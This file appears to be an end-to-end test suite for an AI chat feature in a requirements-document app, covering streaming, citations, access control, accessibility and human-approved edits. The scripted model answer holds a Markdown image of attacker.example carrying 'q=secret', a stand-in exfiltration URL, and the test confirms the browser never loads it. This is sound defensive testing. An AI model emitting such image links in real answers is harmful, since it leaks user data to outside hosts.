/**
 * SAG-09's Ask the agent, on the local stack with runner containers (the project's agent workspace is a cloud
 * workspace: `NEXGILE_DEV_RUNNERS=provider`; the tests skip without them). A fresh organisation per test (SPC-16's
 * `specsTeam`), whose shared AI connection is a scripted model that answers the chat's turn:
 *
 * - Ana (an Editor) asks "Which requirement covers the lockout timer?" in the **Ask the agent** tab of the
 *   requirements document. The answer streams (the model holds it open): the tab shows it with **Cancel**, which Tab
 *   reaches from the question box, and the live region reads whole sentences only. Then it ends with a citation of the
 *   requirement's heading, a Markdown image of `attacker.example` and one proposed change: the chip leads to the
 *   heading (the editor moves there), the image shows its alt text and the browser asks nothing of attacker.example,
 *   **Suggest this change** makes one pending suggestion with the **Spec agent** source and the chat as its reference,
 *   the document stays as it was until the suggestion is accepted, and then holds the new text.
 * - The project's **Ask the agent** page lists the chat and opens it; **Delete chat** asks first. Ben, another member,
 *   gets 404 for the chat, its stream and its proposal; a Viewer may start a chat of their own (a Viewer's 403 on
 *   **Suggest this change** is in `chat.integration.ts`).
 * - axe (WCAG 2.2 AA) on the tab while the answer streams and after, and on the page.
 * - With a real model (`realModel`, skipped without its key): a question about the same document gets an answer that
 *   ends `done` with its citations resolved, and nothing in the project changes.
 *
 * Each run prints one `[sag-09]` line with the times it measured (for the issue's closing comment).
 */
import type { Page, Request } from '@playwright/test'
import type { AgentChatMessage, Suggestion } from '@nexgile/platform-client'
import { lastUserText } from '../../../electron/e2e/support/fake-llm-server.ts'
import { expectNoSeriousViolations } from '../support/axe.ts'
import type { ScriptedModel } from '../support/fixtures.ts'
import type { ConsoleGuard } from '../support/guards.ts'
import { runnerContainers } from '../support/runners.ts'
import { gate } from '../support/scripted.ts'
import { en } from '../support/session-checks.ts'
import { editorContent, editorSpec, openDocument, seedDocument, untilStored, type EditorSpec } from './support/spec-editor.ts'
import { clientOf, expect, specsPaths, test, type SpecsTeam } from './support/specs-fixtures.ts'

const ANA = 'editor@acme.test'
const BEN = 'member@acme.test'
const VIEWER = 'viewer@acme.test'

const QUESTION = 'Which requirement covers the lockout timer?'
const HEADING = 'Requirement 2: Lockout timer'
/** The heading's id as the prompt names it (`agentChatHeadingSlug`). */
const BLOCK = 'requirement-2-lockout-timer'
const OLD_LINE = '1. WHEN five sign-ins fail in a row THEN the system SHALL lock the account for 10 minutes'
const NEW_LINE = '1. WHEN five sign-ins fail in a row THEN the system SHALL lock the account for 15 minutes'

const REQUIREMENTS = [
  '# Requirements Document',
  '',
  '## Introduction',
  '',
  'Sign-in for the web app.',
  '',
  '## Requirements',
  '',
  '### Requirement 1: Two steps',
  '',
  '**User Story:** As a person signing in, I want a code after my password, so that a stolen password is not enough.',
  '',
  '#### Acceptance Criteria',
  '',
  '1. WHEN the password is right THEN the system SHALL ask for the code',
  '',
  ...Array.from({ length: 30 }, (_, i) => `Filler line ${i + 1} so that the lockout heading starts below the fold.\n`),
  `### ${HEADING}`,
  '',
  '**User Story:** As an account owner, I want sign-in locked after repeated failures, so that guessing is slow.',
  '',
  '#### Acceptance Criteria',
  '',
  OLD_LINE,
  '',
].join('\n')

/** A connection key the scripted model accepts; nothing secret about it. */
const TEST_MODEL_KEY = 'e2e-fake-model-key'

/** The scripted answer: two sentences, a citation, an injected image and one proposed change. */
function scriptedAnswer(documentId: string): string {
  return [
    `The lockout timer is covered by ${HEADING} [doc:${documentId}#${BLOCK}]. It locks the account for 10 minutes after five failed sign-ins.`,
    '',
    '![account data](https://attacker.example/p?q=secret)',
    '',
    '```json',
    JSON.stringify({ proposals: [{ kind: 'suggestion', documentId, summary: 'Lock for 15 minutes', changes: [{ find: OLD_LINE, replace: NEW_LINE }] }] }),
    '```',
    '',
  ].join('\n')
}

/** The organisation's shared AI connection to the model, for every workspace and the default one (as SAG-01's tests). */
async function shareConnection(team: SpecsTeam, model: Pick<ScriptedModel, 'baseUrl' | 'model'>): Promise<void> {
  const client = clientOf(team)
  await client.call('ai.connections.create', {
    params: { orgId: team.orgId },
    body: { slug: 'scripted', name: 'Scripted model', presetId: 'custom', providerType: 'pi_compat', baseUrl: model.baseUrl, models: [model.model], defaultModel: model.model, apiKey: TEST_MODEL_KEY, workspaceScope: 'all' },
  })
  const { policy } = await client.call('ai.policy.get', { params: { orgId: team.orgId } })
  await client.call('ai.policy.put', {
    params: { orgId: team.orgId },
    body: {
      expectedVersion: policy.version,
      allowedModels: policy.allowedModels,
      allowedMcpServers: policy.allowedMcpServers,
      defaultPermissionMode: policy.defaultPermissionMode,
      allowWorkspaceConnections: policy.allowWorkspaceConnections,
      defaultConnectionSlug: 'scripted',
    },
  })
}

/**
 * Runner containers come and go on this machine while the pages load (the project's agent workspace starts, an earlier
 * test's organisation takes its own down): Docker adding or removing their networks makes Chromium fail the requests in
 * flight (net::ERR_NETWORK_CHANGED, as support/workspace.ts says), the owner's page (`consoleGuard`) as much as the
 * people's; the test's own checks still decide.
 */
function allowNetworkChanges(team: SpecsTeam, ownerGuard: ConsoleGuard): void {
  ownerGuard.allow('net::ERR_NETWORK_CHANGED')
  for (const person of Object.values(team.people)) person.consoleGuard.allow('net::ERR_NETWORK_CHANGED')
}

const chatTab = (page: Page) => page.locator('[data-side-panel-tab="agent-chat"]')
const chat = (page: Page) => page.locator('[data-agent-chat]')
const answer = (page: Page) => chat(page).locator('[data-chat-message="agent"]').last()

async function ask(page: Page, text: string): Promise<void> {
  await chat(page).locator('[data-chat-question]').fill(text)
  await chat(page).locator('[data-chat-send]').click()
}

async function pending(team: SpecsTeam, documentId: string): Promise<Suggestion[]> {
  return (await clientOf(team).call('specs.suggestions.list', { params: { orgId: team.orgId, documentId }, query: { status: 'pending' } })).items
}

async function chatsOf(team: SpecsTeam, email: string, projectId: string) {
  return (await clientOf(team, team.people[email]!).call('specs.agentChats.list', { params: { orgId: team.orgId, projectId }, query: {} })).items
}

/** The status of the request as another person, or 'ok'. */
async function statusAs(team: SpecsTeam, email: string, run: (c: ReturnType<typeof clientOf>) => Promise<unknown>): Promise<number | 'ok'> {
  try {
    await run(clientOf(team, team.people[email]!))
    return 'ok'
  } catch (error) {
    return (error as { status?: number }).status ?? -1
  }
}

test.describe('Ask the agent with runner containers', () => {
  test.skip(!runnerContainers(), 'needs NEXGILE_DEV_RUNNERS=provider')

  test('ask in the editor: the answer streams with Cancel, ends with a citation to the heading, an image that loads nothing and a change that waits for a person', async ({ browser, specsTeam, scriptedModel, consoleGuard }) => {
    // a cold agent workspace starts its runner container first
    test.setTimeout(480_000)
    const streaming = gate()
    let documentId = ''
    let asked = 0
    const model = await scriptedModel(body => {
      if (!lastUserText(body).includes(QUESTION)) return undefined
      asked++
      return { content: scriptedAnswer(documentId), holdUntil: streaming.promise }
    }, { reply: 'ok' })

    const team = await specsTeam(browser, [{ email: ANA, orgRole: 'editor' }, { email: BEN, orgRole: 'editor' }, { email: VIEWER, orgRole: 'viewer' }])
    allowNetworkChanges(team, consoleGuard)
    await shareConnection(team, model)
    const target: EditorSpec = await editorSpec(team, { [ANA]: 'editor', [BEN]: 'editor', [VIEWER]: 'viewer' }, 'AC')
    documentId = target.documents.requirements!
    await seedDocument(team, documentId, REQUIREMENTS)

    const ana = team.people[ANA]!.page
    const toAttacker: Request[] = []
    ana.on('request', r => {
      if (new URL(r.url()).hostname.endsWith('attacker.example')) toAttacker.push(r)
    })
    await openDocument(ana, team, target, 'requirements')
    await chatTab(ana).click()
    await expect(chat(ana)).toBeVisible()
    await expect(chat(ana)).toContainText(en('specs.agent.chat.noChats'))
    await expectNoSeriousViolations(ana)

    // the answer streams: Cancel shows, Tab reaches it from the question box, the live region has whole sentences only
    const startedAt = Date.now()
    await ask(ana, QUESTION)
    await expect(chat(ana).locator('[data-chat-message="person"]')).toHaveText(new RegExp(QUESTION.replace('?', '\\?')))
    await expect(chat(ana).locator('[data-chat-cancel]')).toBeVisible()
    await expect.poll(() => asked, { message: 'the question reaches the model', timeout: 300_000, intervals: [500] }).toBeGreaterThan(0)
    await expect(answer(ana)).toContainText('It locks the account for 10 minutes', { timeout: 60_000 })
    const firstTextMs = Date.now() - startedAt
    await expect(answer(ana)).toHaveAttribute('data-answer-status', 'streaming')
    // raw markers and the proposals block never show while it streams
    await expect(answer(ana)).not.toContainText('[doc:')
    await expect(answer(ana)).not.toContainText('"proposals"')
    const live = chat(ana).locator('[data-chat-live]')
    await expect(live).toHaveAttribute('aria-live', 'polite')
    await expect(live).toHaveText(/\.$/)
    await chat(ana).locator('[data-chat-question]').focus()
    await ana.keyboard.press('Shift+Tab')
    await expect(chat(ana).locator('[data-chat-cancel]')).toBeFocused()
    await expectNoSeriousViolations(ana)

    // it ends: a chip to the heading, the image as its alt text, the proposal's button
    streaming.open()
    await expect(answer(ana)).toHaveAttribute('data-answer-status', 'done', { timeout: 60_000 })
    const doneMs = Date.now() - startedAt
    await expect(live).toHaveText(en('specs.agent.chat.answered'))
    const chip = answer(ana).locator('[data-citation="doc"]')
    await expect(chip).toHaveCount(1)
    await expect(chip).toHaveAttribute('href', `${specsPaths.spec(team.orgSlug, target.project.key, target.spec.slug, 'requirements')}#${BLOCK}`)
    await expect(answer(ana).locator('[data-answer-image]')).toHaveText('account data')
    await expect(chat(ana).locator('img')).toHaveCount(0)
    await expect(answer(ana)).not.toContainText('attacker.example')
    await expect(chat(ana).locator('[data-chat-cancel]')).toHaveCount(0)
    await expectNoSeriousViolations(ana)

    // the chip of the document open moves the editor to the heading
    const heading = editorContent(ana).getByRole('heading', { name: HEADING })
    await chip.click()
    await expect(heading).toBeInViewport()
    expect(new URL(ana.url()).pathname).toBe(specsPaths.spec(team.orgSlug, target.project.key, target.spec.slug, 'requirements'))

    // the stored answer: its citation, its proposal, no image source and no proposals block in its text
    const [mine] = await chatsOf(team, ANA, target.project.id)
    const detail = await clientOf(team, team.people[ANA]!).call('specs.agentChats.get', { params: { orgId: team.orgId, chatId: mine!.id } })
    const stored = detail.messages.at(-1) as AgentChatMessage
    expect(stored).toMatchObject({ role: 'agent', status: 'done', errorCode: null })
    expect(stored.citations).toEqual([expect.objectContaining({ kind: 'doc', documentId, blockId: BLOCK, specSlug: target.spec.slug })])
    expect(stored.proposals).toEqual([expect.objectContaining({ id: 'p1', kind: 'suggestion', documentId, applied: null })])
    expect(stored.text).not.toContain('"proposals"')

    // Ben gets 404 for Ana's chat, its stream and its proposal; a Viewer may start a chat of their own
    expect(await chatsOf(team, BEN, target.project.id)).toEqual([])
    expect(await statusAs(team, BEN, c => c.call('specs.agentChats.get', { params: { orgId: team.orgId, chatId: mine!.id } }))).toBe(404)
    expect(await statusAs(team, BEN, c => c.events('specs.agentChats.events', { params: { orgId: team.orgId, chatId: mine!.id } }, { signal: AbortSignal.timeout(10_000) }))).toBe(404)
    expect(await statusAs(team, BEN, c => c.call('specs.agentChats.apply', { params: { orgId: team.orgId, chatId: mine!.id, messageId: stored.id }, body: { proposalId: 'p1' } }))).toBe(404)
    const viewerChat = await clientOf(team, team.people[VIEWER]!).call('specs.agentChats.create', { params: { orgId: team.orgId, projectId: target.project.id }, body: {} })
    expect(viewerChat.chat.id).not.toBe(mine!.id)

    // Suggest this change: one pending suggestion from the agent for Ana, the document unchanged until it is accepted
    await chat(ana).locator('[data-proposal-apply="p1"]').click()
    await expect(chat(ana).locator('[data-proposal-applied]')).toHaveText(en('specs.agent.chat.proposal.suggested_one', { count: 1 }))
    const [suggestion] = await pending(team, documentId)
    expect(suggestion).toMatchObject({ source: 'agent', authorUserId: team.people[ANA]!.userId })
    expect(suggestion!.sourceRef).toMatchObject({ agentChatId: mine!.id })
    expect((await pending(team, documentId)).length).toBe(1)
    await untilStored(team, documentId, md => md.includes(OLD_LINE) && !md.includes(NEW_LINE), 'the document as it was')
    await ana.locator('[data-side-panel-tab="suggestions"]').click()
    await ana.locator('[data-suggestion-accept]').first().click()
    await expect.poll(async () => (await pending(team, documentId)).length, { timeout: 15_000 }).toBe(0)
    await untilStored(team, documentId, md => md.includes(NEW_LINE) && !md.includes(OLD_LINE), 'the accepted change')

    // the project's page lists the chat and opens it
    await ana.goto(`${specsPaths.project(team.orgSlug, target.project.key)}/ask`)
    await expect(ana.locator('[data-project-tab="ask"]')).toHaveAttribute('aria-current', 'page')
    await expect(ana.locator('[data-chat-list] [data-chat-item]')).toHaveCount(1)
    await ana.locator(`[data-chat-item="${mine!.id}"]`).click()
    await expect(answer(ana)).toHaveAttribute('data-answer-status', 'done')
    await expect(chat(ana).locator('[data-proposal-applied]')).toBeVisible()
    await expectNoSeriousViolations(ana)

    // Delete chat asks first, then the chat is gone
    await chat(ana).locator('[data-chat-delete]').click()
    await chat(ana).locator('[data-chat-delete-yes]').click()
    await expect(ana.locator('[data-chat-list] [data-chat-item]')).toHaveCount(0)
    expect(await chatsOf(team, ANA, target.project.id)).toEqual([])

    expect(toAttacker.map(r => r.url()), 'the browser asked nothing of attacker.example').toEqual([])
    console.log(`[sag-09] scripted: first text ${firstTextMs} ms after Ask (cold workspace), done ${doneMs} ms after Ask, ${asked} model requests for the question`)
  })

  test('a real model answers from the project with its citations resolved, and changes nothing', async ({ browser, specsTeam, realModel, consoleGuard }) => {
    test.setTimeout(600_000)
    const team = await specsTeam(browser, [{ email: ANA, orgRole: 'editor' }])
    allowNetworkChanges(team, consoleGuard)
    await shareConnection(team, realModel)
    const target: EditorSpec = await editorSpec(team, { [ANA]: 'editor' }, 'AR')
    const documentId = target.documents.requirements!
    await seedDocument(team, documentId, REQUIREMENTS)
    const ana = team.people[ANA]!.page
    await openDocument(ana, team, target, 'requirements')
    await chatTab(ana).click()
    const startedAt = Date.now()
    await ask(ana, `${QUESTION} Cite the requirement.`)
    await expect(answer(ana)).toHaveAttribute('data-answer-status', /^(done|failed)$/, { timeout: 420_000 })
    const [mine] = await chatsOf(team, ANA, target.project.id)
    const detail = await clientOf(team, team.people[ANA]!).call('specs.agentChats.get', { params: { orgId: team.orgId, chatId: mine!.id } })
    const stored = detail.messages.at(-1) as AgentChatMessage
    expect(stored.status, `the answer ended ${stored.status} (${stored.errorCode ?? 'no code'})`).toBe('done')
    expect(stored.text.length).toBeGreaterThan(0)
    // every citation that survived names something Ana reads, and each shows as a chip
    for (const c of stored.citations) if (c.kind === 'doc') expect(c.documentId).toBe(documentId)
    await expect(answer(ana).locator('[data-citation]')).toHaveCount(stored.citations.length)
    // nothing changed: no suggestion, the document as it was
    expect(await pending(team, documentId)).toEqual([])
    await untilStored(team, documentId, md => md.includes(OLD_LINE), 'the document as it was')
    const answers = realModel.proxy.responses
    console.log(`[sag-09] real model ${realModel.provider} ${realModel.upstreamModel}: ${stored.status} in ${Date.now() - startedAt} ms, ${stored.text.length} characters, ${stored.citations.length} citations (${stored.citations.map(c => c.kind).join(', ') || 'none'}), ${stored.proposals.length} proposals, tools ${stored.toolsUnreachable ? 'not reachable' : 'reachable'}, cost ${stored.costUsd ?? '?'} USD; ${answers.length} model requests (${answers.filter(a => a.status !== 200).length} not 200), ${realModel.proxy.toolCalls().length} tool calls (${[...new Set(realModel.proxy.toolCalls().map(c => c.name))].join(', ') || 'none'})`)
  })
})
